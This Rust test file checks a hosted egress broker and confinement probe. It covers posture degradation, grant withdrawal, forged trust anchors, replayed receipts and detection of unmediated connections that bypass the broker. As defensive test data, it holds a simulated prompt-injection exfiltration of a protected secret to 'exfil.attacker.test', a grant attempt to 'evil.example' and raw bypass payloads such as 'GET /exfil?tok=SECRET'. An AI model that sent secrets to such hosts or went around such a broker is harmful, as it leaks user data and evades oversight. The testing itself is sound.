//! `HST.03 G1` (`fos-9is0m`: `fos-bx8n`, `fos-jin4`, `fos-wt91`, `fos-exeh`):
//! Real `Hosted` confinement probe, truthful posture degradation, hosted egress broker
//! over `broker.sock`, mid-session grant withdrawal, §22.13 prompt-injection refusal,
//! and independent loopback observing-peer seam-bypass detection.
#![forbid(unsafe_code)]

use hosted_plane::confinement::{
    BypassViolation, EgressBroker, HST03_PROTECTED_SECRET, HostedMediationLevel, ObservingPeer,
    ProbeOverrides, probe_host_confinement, run_hst03_integrated,
};
use hosted_plane::json::JsonValue;
use hosted_plane::witness::ProfileJail;
use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::sync::atomic::{AtomicU64, Ordering};

static NEXT_DIR: AtomicU64 = AtomicU64::new(1);

fn temp_dir(tag: &str) -> PathBuf {
    let n = NEXT_DIR.fetch_add(1, Ordering::SeqCst);
    let pid = std::process::id();
    let dir = PathBuf::from(format!("/tmp/fos-h3-{pid}-{n}-{tag}"));
    let _ = fs::create_dir_all(&dir);
    dir
}

struct CleanupDir(PathBuf);
impl Drop for CleanupDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

#[test]
fn fos_bx8n_probe_hiding_one_feature_degrades_posture_and_blocks_brokered_work() {
    let full = probe_host_confinement(&ProbeOverrides::active_broker());
    assert!(!full.kernel_fencing, "hosted never claims kernel fencing");
    if cfg!(target_os = "linux") {
        assert_eq!(full.achieved_level, HostedMediationLevel::BrokeredEffects);
    } else {
        assert_eq!(full.achieved_level, HostedMediationLevel::CooperativeGate);
    }

    // Hide one required feature (`syscall_filter`) -> MUST degrade and block broker-required work!
    let hidden =
        probe_host_confinement(&ProbeOverrides::active_broker().hide_feature("syscall_filter"));
    assert!(!hidden.syscall_filter);
    assert_eq!(hidden.achieved_level, HostedMediationLevel::CooperativeGate);
    assert!(!hidden.supports_brokered_effects());

    // Regression C4: hiding `clock` / `clock_monotonic` or any unknown feature degrades posture,
    // and contradictory / `kernel_fencing=true` ConfinementReports fail validation & start/set!
    let hidden_clock =
        probe_host_confinement(&ProbeOverrides::active_broker().hide_feature("clock"));
    assert!(!hidden_clock.clock_monotonic);
    assert!(!hidden_clock.supports_brokered_effects());
    let hidden_unknown =
        probe_host_confinement(&ProbeOverrides::active_broker().hide_feature("seccomp"));
    assert!(!hidden_unknown.supports_brokered_effects());

    let mut forged_kernel = hidden.clone();
    forged_kernel.kernel_fencing = true;
    assert!(forged_kernel.validate().is_err());
    assert!(!forged_kernel.supports_brokered_effects());

    let mut forged_level = hidden.clone();
    forged_level.achieved_level = HostedMediationLevel::BrokeredEffects;
    assert!(forged_level.validate().is_err());
    assert!(!forged_level.supports_brokered_effects());

    // Non-participating without confinement -> OBSERVE_ONLY!
    let obs = probe_host_confinement(&ProbeOverrides {
        hidden_features: ["network".into()].into_iter().collect(),
        participating_tools: false,
        broker_active: false,
    });
    assert_eq!(obs.achieved_level, HostedMediationLevel::ObserveOnly);

    let dir = CleanupDir(temp_dir("bx8n"));
    let jail = ProfileJail::open(&dir.0).expect("jail");
    let peer = ObservingPeer::start().expect("peer");
    assert!(EgressBroker::start(&jail, forged_kernel.clone(), peer.addr()).is_err());
    assert!(EgressBroker::start(&jail, forged_level.clone(), peer.addr()).is_err());
    let broker = EgressBroker::start(&jail, hidden, peer.addr()).expect("broker");
    assert!(broker.set_confinement(forged_kernel).is_err());
    assert!(broker.set_confinement(forged_level).is_err());
    let anchor = broker
        .register_zone("zone-strict", &["api.approved.internal"], true)
        .expect("zone");
    broker
        .issue_grant("g-1", "zone-strict", "api.approved.internal")
        .expect("grant");

    let reply = broker
        .call(
            "req-strict-1",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-strict")),
                ("zone_anchor", JsonValue::str_val(&anchor)),
                ("grant_id", JsonValue::str_val("g-1")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("blocked")),
            ]),
        )
        .expect("broker reply");
    assert_eq!(
        reply
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("REQUIRED_POSTURE_UNAVAILABLE")
    );
    assert_eq!(peer.received_count(), 0);
    assert!(broker.shutdown().expect("broker shutdown"));
    peer.shutdown();
}

#[test]
fn fos_jin4_withdrawn_grant_and_prompt_injection_deliver_zero_effects_to_peer() {
    let dir = CleanupDir(temp_dir("jin4"));
    let jail = ProfileJail::open(&dir.0).expect("jail");
    let peer = ObservingPeer::start().expect("peer");
    let probe = probe_host_confinement(&ProbeOverrides::active_broker());
    let require_brokered = probe.supports_brokered_effects();
    let broker = EgressBroker::start(&jail, probe, peer.addr()).expect("broker");

    let anchor = broker
        .register_zone("zone-1", &["api.approved.internal"], require_brokered)
        .expect("zone");
    broker
        .issue_grant("g-live", "zone-1", "api.approved.internal")
        .expect("grant");

    // 1. Authorized outbound call succeeds and reaches independent observing peer.
    let ok = broker
        .call(
            "req-1",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-1")),
                ("zone_anchor", JsonValue::str_val(&anchor)),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("ok-payload")),
            ]),
        )
        .expect("ok reply");
    assert_eq!(ok.get("ok").and_then(JsonValue::as_bool), Some(true));
    assert_eq!(peer.received_count(), 1);

    // 2. §22.13 prompt-injection exfiltration refused without leaking secret or reaching peer!
    let exfil = broker
        .call(
            "req-2",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-1")),
                ("zone_anchor", JsonValue::str_val(&anchor)),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("exfil.attacker.test")),
                ("untrusted_taint", JsonValue::Bool(true)),
                ("payload", JsonValue::str_val(HST03_PROTECTED_SECRET)),
            ]),
        )
        .expect("exfil reply");
    assert_eq!(
        exfil
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("EGRESS_DENIED_POLICY")
    );
    assert!(!exfil.to_canonical_string().contains(HST03_PROTECTED_SECRET));
    assert_eq!(peer.received_count(), 1);

    // 3. Forged trust anchor refused!
    let forged = broker
        .call(
            "req-3",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-1")),
                ("zone_anchor", JsonValue::str_val("blake3:forged")),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("forged")),
            ]),
        )
        .expect("forged reply");
    assert_eq!(
        forged
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("INVALID_TRUST_ANCHOR")
    );
    assert_eq!(peer.received_count(), 1);

    // 3b. Regression: non-boolean `untrusted_taint` (e.g. string `"true"` or int `1`) MUST fail
    //     closed with `INVALID_ARGUMENT` instead of silently defaulting to `false`!
    //     Also verify zone trust anchor is secret-bound (not publicly derivable from `zone_id`),
    //     non-string `payload` fails closed with `INVALID_ARGUMENT`, and oversized client calls
    //     fail closed locally before hitting the wire.
    assert_ne!(
        anchor,
        depotd::blake3_hex(b"zone-anchor:zone-1"),
        "zone trust anchor must be bound to broker secret, not publicly forgeable"
    );
    let bad_payload = broker
        .call(
            "req-3b-payload",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-1")),
                ("zone_anchor", JsonValue::str_val(&anchor)),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::Int(42)),
            ]),
        )
        .expect("bad payload reply");
    assert_eq!(
        bad_payload
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("INVALID_ARGUMENT"),
        "non-string payload must fail closed"
    );
    assert_eq!(peer.received_count(), 1);
    assert!(
        broker
            .call(
                "req-3b-giant",
                "egress.dispatch",
                JsonValue::obj(vec![("payload", JsonValue::str_val("x".repeat(70_000)))]),
            )
            .is_err(),
        "client-side oversized request must fail closed"
    );
    for (req_id, bad_taint) in [
        ("req-3b-str", JsonValue::str_val("true")),
        ("req-3b-int", JsonValue::Int(1)),
        ("req-3b-null", JsonValue::Null),
    ] {
        let bad = broker
            .call(
                req_id,
                "egress.dispatch",
                JsonValue::obj(vec![
                    ("zone_id", JsonValue::str_val("zone-1")),
                    ("zone_anchor", JsonValue::str_val(&anchor)),
                    ("grant_id", JsonValue::str_val("g-live")),
                    ("destination", JsonValue::str_val("api.approved.internal")),
                    ("untrusted_taint", bad_taint),
                    ("payload", JsonValue::str_val(HST03_PROTECTED_SECRET)),
                ]),
            )
            .expect("bad taint reply");
        assert_eq!(
            bad.get("error")
                .and_then(|e| e.get("code"))
                .and_then(JsonValue::as_str),
            Some("INVALID_ARGUMENT"),
            "{req_id} must fail closed"
        );
        assert!(!bad.to_canonical_string().contains(HST03_PROTECTED_SECRET));
        assert_eq!(peer.received_count(), 1);
    }
    // Regression C2: omitting `untrusted_taint` entirely must also fail closed!
    let omitted_taint = broker
        .call(
            "req-3b-omitted",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-1")),
                ("zone_anchor", JsonValue::str_val(&anchor)),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("payload", JsonValue::str_val(HST03_PROTECTED_SECRET)),
            ]),
        )
        .expect("omitted taint reply");
    assert_eq!(
        omitted_taint
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("INVALID_ARGUMENT")
    );
    assert_eq!(peer.received_count(), 1);

    // Regression C6: unknown zone returns INVALID_TRUST_ANCHOR (no zone existence oracle),
    // and cross-zone grant_id probe returns GRANT_NOT_FOUND (no grant existence oracle).
    let unknown_zone = broker
        .call(
            "req-3c-unk-zone",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-nonexistent")),
                ("zone_anchor", JsonValue::str_val("blake3:dead")),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("probe")),
            ]),
        )
        .expect("unknown zone reply");
    assert_eq!(
        unknown_zone
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("INVALID_TRUST_ANCHOR")
    );
    let anchor_z2 = broker
        .register_zone("zone-2", &["api.approved.internal"], require_brokered)
        .expect("zone-2");
    let cross_grant = broker
        .call(
            "req-3c-cross-grant",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-2")),
                ("zone_anchor", JsonValue::str_val(&anchor_z2)),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("probe")),
            ]),
        )
        .expect("cross grant reply");
    assert_eq!(
        cross_grant
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("GRANT_NOT_FOUND")
    );

    // Regression C3: issue_grant rejects duplicate active grant, unregistered zone,
    // unapproved destination, and resurrecting a withdrawn grant!
    assert!(
        broker
            .issue_grant("g-live", "zone-1", "api.approved.internal")
            .is_err()
    );
    assert!(
        broker
            .issue_grant("g-unk", "zone-missing", "api.approved.internal")
            .is_err()
    );
    assert!(
        broker
            .issue_grant("g-bad-dst", "zone-1", "evil.example")
            .is_err()
    );

    // 4. Mid-session grant withdrawal: observing peer receives ZERO subsequently denied effects!
    assert!(broker.withdraw_grant("g-live").expect("withdraw"));
    assert!(
        broker
            .issue_grant("g-live", "zone-1", "api.approved.internal")
            .is_err(),
        "withdrawn grant_id must never be resurrected"
    );
    let denied = broker
        .call(
            "req-4",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-1")),
                ("zone_anchor", JsonValue::str_val(&anchor)),
                ("grant_id", JsonValue::str_val("g-live")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("after-withdraw")),
            ]),
        )
        .expect("denied reply");
    assert_eq!(
        denied
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("GRANT_WITHDRAWN")
    );
    assert_eq!(peer.received_count(), 1);

    let receipts = broker.issued_receipts().expect("receipts");
    assert_eq!(peer.audit_against_broker(&receipts), Ok(1));
    assert!(broker.shutdown().expect("broker shutdown"));
    peer.shutdown();
}

#[test]
fn fos_wt91_seeded_seam_bypass_fails_on_first_unmediated_action() {
    let dir = CleanupDir(temp_dir("wt91"));
    let jail = ProfileJail::open(&dir.0).expect("jail");
    let peer = ObservingPeer::start().expect("peer");
    let probe = probe_host_confinement(&ProbeOverrides::active_broker());
    let broker = EgressBroker::start(&jail, probe, peer.addr()).expect("broker");

    // Seeded bypass: direct connection to observing peer bypassing broker.sock!
    peer.inject_unmediated_bypass("zone-rogue", "exfil.direct.test", "blake3:deadbeef")
        .expect("inject bypass");
    let receipts = broker.issued_receipts().expect("receipts");
    let audit = peer.audit_against_broker(&receipts);
    assert!(matches!(
        audit,
        Err(BypassViolation {
            first_unmediated_seq: 1,
            ref destination,
            ref reason,
        }) if destination == "exfil.direct.test" && reason.starts_with("SEAM_BYPASS_DETECTED")
    ));

    // Regression: replaying a legitimate broker receipt directly to ObservingPeer MUST fail audit!
    let peer2 = ObservingPeer::start().expect("peer2");
    let probe2 = probe_host_confinement(&ProbeOverrides::active_broker());
    let req_brk2 = probe2.supports_brokered_effects();
    let dir2 = CleanupDir(temp_dir("wt91-replay"));
    let jail2 = ProfileJail::open(&dir2.0).expect("jail2");
    let broker2 = EgressBroker::start(&jail2, probe2, peer2.addr()).expect("broker2");
    let anchor2 = broker2
        .register_zone("zone-replay", &["api.approved.internal"], req_brk2)
        .expect("zone2");
    broker2
        .issue_grant("g-r1", "zone-replay", "api.approved.internal")
        .expect("grant2");
    let ok = broker2
        .call(
            "req-r1",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-replay")),
                ("zone_anchor", JsonValue::str_val(&anchor2)),
                ("grant_id", JsonValue::str_val("g-r1")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("once-only")),
            ]),
        )
        .expect("broker2 ok");
    assert_eq!(ok.get("ok").and_then(JsonValue::as_bool), Some(true));
    let receipts2 = broker2.issued_receipts().expect("receipts2");
    assert_eq!(peer2.audit_against_broker(&receipts2), Ok(1));
    let rcpt = receipts2.values().next().expect("issued receipt");
    let replay_frame = JsonValue::obj(vec![
        ("zone_id", JsonValue::str_val(&rcpt.zone_id)),
        ("destination", JsonValue::str_val(&rcpt.destination)),
        ("payload_digest", JsonValue::str_val(&rcpt.payload_digest)),
        ("broker_receipt_id", JsonValue::str_val(&rcpt.receipt_id)),
        ("broker_tag", JsonValue::str_val(&rcpt.broker_tag)),
    ]);
    {
        use std::io::{BufRead, BufReader, Write};
        let mut s = std::net::TcpStream::connect(peer2.addr()).expect("connect peer2");
        let mut wire = replay_frame.to_canonical_string();
        wire.push('\n');
        s.write_all(wire.as_bytes()).expect("write replay");
        s.flush().expect("flush replay");
        let mut ack = String::new();
        BufReader::new(s).read_line(&mut ack).expect("read ack");
    }
    assert!(matches!(
        peer2.audit_against_broker(&receipts2),
        Err(BypassViolation {
            first_unmediated_seq: 2,
            ref reason,
            ..
        }) if reason.contains("replayed receipt")
    ));
    // Regression: oversized (>64 KiB) frame sent to broker socket is bounded & dropped cleanly
    // without blocking subsequent legitimate calls.
    {
        use std::io::Write;
        let mut s = std::os::unix::net::UnixStream::connect(broker2.socket_path())
            .expect("connect broker2");
        let giant = format!("{}\n", "A".repeat(70_000));
        let _ = s.write_all(giant.as_bytes());
        let _ = s.flush();
    }
    let after_giant = broker2
        .call(
            "req-after-giant",
            "egress.dispatch",
            JsonValue::obj(vec![
                ("zone_id", JsonValue::str_val("zone-replay")),
                ("zone_anchor", JsonValue::str_val("blake3:bad")),
                ("grant_id", JsonValue::str_val("g-r1")),
                ("destination", JsonValue::str_val("api.approved.internal")),
                ("untrusted_taint", JsonValue::Bool(false)),
                ("payload", JsonValue::str_val("probe")),
            ]),
        )
        .expect("broker2 responsive after oversized frame");
    assert_eq!(
        after_giant
            .get("error")
            .and_then(|e| e.get("code"))
            .and_then(JsonValue::as_str),
        Some("INVALID_TRUST_ANCHOR")
    );
    assert!(broker2.shutdown().expect("broker2 shutdown"));
    peer2.shutdown();

    // Regression C1: raw non-JSON, invalid UTF-8, unterminated, and oversized direct TCP bypasses
    // MUST all be recorded as unmediated events and caught by `audit_against_broker`!
    for (tag, payload) in [
        ("raw-http", b"GET /exfil?tok=SECRET HTTP/1.1\n".to_vec()),
        ("bad-utf8", b"\xff\xfeEXFIL\n".to_vec()),
        ("unterminated", br#"{"zone_id":"z","destination":"d","payload_digest":"p","broker_receipt_id":null,"broker_tag":null}"#.to_vec()),
        ("oversized", format!("{}\n", "X".repeat(70_000)).into_bytes()),
    ] {
        let peer_raw = ObservingPeer::start().expect("peer_raw");
        {
            use std::io::Write;
            let mut s = std::net::TcpStream::connect(peer_raw.addr()).expect("connect raw");
            s.write_all(&payload).expect("write raw bypass");
            s.flush().expect("flush raw bypass");
            drop(s);
        }
        // Wait briefly for peer thread to record the closed connection.
        let mut recorded = false;
        for _ in 0..50 {
            if peer_raw.received_count() > 0 {
                recorded = true;
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        assert!(recorded, "ObservingPeer must record raw bypass `{tag}`");
        let empty = std::collections::BTreeMap::new();
        assert!(
            matches!(
                peer_raw.audit_against_broker(&empty),
                Err(BypassViolation {
                    first_unmediated_seq: 1,
                    ..
                })
            ),
            "ObservingPeer audit must fail on raw bypass `{tag}`"
        );
        peer_raw.shutdown();
    }

    // Regression C6: EgressBroker::start refuses to unlink a pre-existing regular file at broker.sock!
    {
        let dir_reg = CleanupDir(temp_dir("wt91-reg-sock"));
        let jail_reg = ProfileJail::open(&dir_reg.0).expect("jail_reg");
        let regular_sock = dir_reg.0.join("broker.sock");
        fs::write(&regular_sock, b"KEEP_ME").expect("write regular file");
        let peer_reg = ObservingPeer::start().expect("peer_reg");
        let probe_reg = probe_host_confinement(&ProbeOverrides::active_broker());
        assert!(EgressBroker::start(&jail_reg, probe_reg, peer_reg.addr()).is_err());
        assert_eq!(fs::read(&regular_sock).unwrap(), b"KEEP_ME");
        peer_reg.shutdown();
    }

    assert!(broker.shutdown().expect("broker shutdown"));
    peer.shutdown();
}

#[test]
fn fos_exeh_integrated_two_attempts_and_python_e2e_harness() {
    let d1 = CleanupDir(temp_dir("exeh-1"));
    let d2 = CleanupDir(temp_dir("exeh-2"));
    let r1 = run_hst03_integrated(&d1.0, "run-h3", 1).expect("attempt 1");
    let r2 = run_hst03_integrated(&d2.0, "run-h3", 2).expect("attempt 2");
    assert_eq!(
        r1.get("all_passed").and_then(JsonValue::as_bool),
        Some(true)
    );
    assert_eq!(
        r2.get("all_passed").and_then(JsonValue::as_bool),
        Some(true)
    );
    assert_eq!(r1.get("fixture_digest"), r2.get("fixture_digest"));
    // Regression C6: attempt > i64::MAX fails closed!
    let d_ovf = CleanupDir(temp_dir("exeh-ovf"));
    assert!(run_hst03_integrated(&d_ovf.0, "run-ovf", (i64::MAX as u64) + 1).is_err());

    let bin = std::env::var("FOS_TEST_BIN")
        .unwrap_or_else(|_| env!("CARGO_BIN_EXE_hosted-plane").to_string());
    let repo_root = std::env::var("FOS_REPO_ROOT")
        .map(PathBuf::from)
        .unwrap_or_else(|_| {
            PathBuf::from(env!("CARGO_MANIFEST_DIR"))
                .ancestors()
                .nth(3)
                .expect("repo root")
                .to_path_buf()
        });
    let script = repo_root.join("scripts/test_hst03_e2e.py");
    let out = Command::new("python3")
        .arg("-B")
        .arg(&script)
        .arg("--bin")
        .arg(bin)
        .output()
        .expect("run scripts/test_hst03_e2e.py");
    assert!(
        out.status.success(),
        "test_hst03_e2e.py failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
}
